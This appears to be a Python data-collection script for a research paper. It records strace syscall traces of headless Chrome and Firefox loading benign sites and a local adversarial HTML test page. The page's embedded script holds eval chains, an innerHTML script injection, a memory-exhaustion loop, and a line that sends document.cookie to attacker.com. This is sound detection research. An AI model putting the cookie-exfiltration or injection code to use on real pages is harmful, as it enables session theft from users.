#!/usr/bin/env python3
"""
Paper 5: Massive Strace Collection
Собираем 50 benign + 50 adversarial для V8 и SpiderMonkey
"""
import subprocess
import json
import pathlib
import time
import os

OUTPUT_DIR = pathlib.Path("data/strace_massive")
OUTPUT_DIR.mkdir(parents=True, exist_ok=True)

REAL_SITES = [
    "https://example.com",
    "https://httpbin.org/get",
    "https://www.wikipedia.org",
    "https://www.github.com",
    "https://www.stackoverflow.com"
]

# Adversarial payloads (embedded in HTML)
ADVERSARIAL_HTML = """<!DOCTYPE html>
<html>
<head><title>Test</title></head>
<body>
<script>
// Eval chain (CWE-94)
eval("eval('1+1')");
eval("eval('eval(\"1+1\")')");

// DOM manipulation (CWE-79)
for(let i=0; i<100; i++) {
    var d = document.createElement("div");
    d.innerHTML = "<script>console.log('xss')</script>";
    document.body.appendChild(d);
}

// Resource exhaustion (CWE-400)
var arr = [];
for(let i=0; i<10000; i++) {
    arr.push(new Array(1000).fill(i));
}

// Data exfiltration pattern
var data = document.cookie;
fetch("http://attacker.com/steal?data=" + encodeURIComponent(data));
</script>
</body>
</html>"""

def collect_strace(browser, url, output_name, duration=8):
    """Collect strace from browser process"""
    output_file = OUTPUT_DIR / f"{output_name}.strace"
    
    if browser == "chrome":
        cmd = [
            "strace", "-f", "-e", "trace=process,network,file,ipc,memory",
            "-o", str(output_file),
            "google-chrome",
            "--headless",
            "--no-sandbox",
            "--disable-gpu",
            "--disable-dev-shm-usage",
            "--dump-dom",
            url
        ]
    elif browser == "firefox":
        cmd = [
            "strace", "-f", "-e", "trace=process,network,file,ipc,memory",
            "-o", str(output_file),
            "firefox",
            "--headless",
            "--url", url
        ]
    
    print(f"  Collecting {output_name} ({browser})...")
    proc = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(duration)
    proc.terminate()
    try:
        proc.wait(timeout=5)
    except:
        proc.kill()
    
    return output_file

def main():
    print("=" * 80)
    print("Paper 5: Massive Strace Collection")
    print("=" * 80)
    
    # 1. Benign traces (real sites)
    print("\n[1/4] Collecting benign traces...")
    for i in range(50):
        site = REAL_SITES[i % len(REAL_SITES)]
        collect_strace("chrome", site, f"chrome_benign_{i:03d}", duration=8)
        collect_strace("firefox", site, f"firefox_benign_{i:03d}", duration=8)
    
    # 2. Adversarial traces (local HTML with payloads)
    print("\n[2/4] Creating adversarial HTML files...")
    adv_dir = OUTPUT_DIR / "adversarial_html"
    adv_dir.mkdir(exist_ok=True)
    
    for i in range(50):
        html_file = adv_dir / f"adv_{i:03d}.html"
        html_file.write_text(ADVERSARIAL_HTML)
        
        file_url = f"file://{html_file.absolute()}"
        collect_strace("chrome", file_url, f"chrome_adv_{i:03d}", duration=8)
        collect_strace("firefox", file_url, f"firefox_adv_{i:03d}", duration=8)
    
    print("\n" + "=" * 80)
    print("Collection complete!")
    print(f"Output: {OUTPUT_DIR}")
    print("=" * 80)

if __name__ == "__main__":
    main()
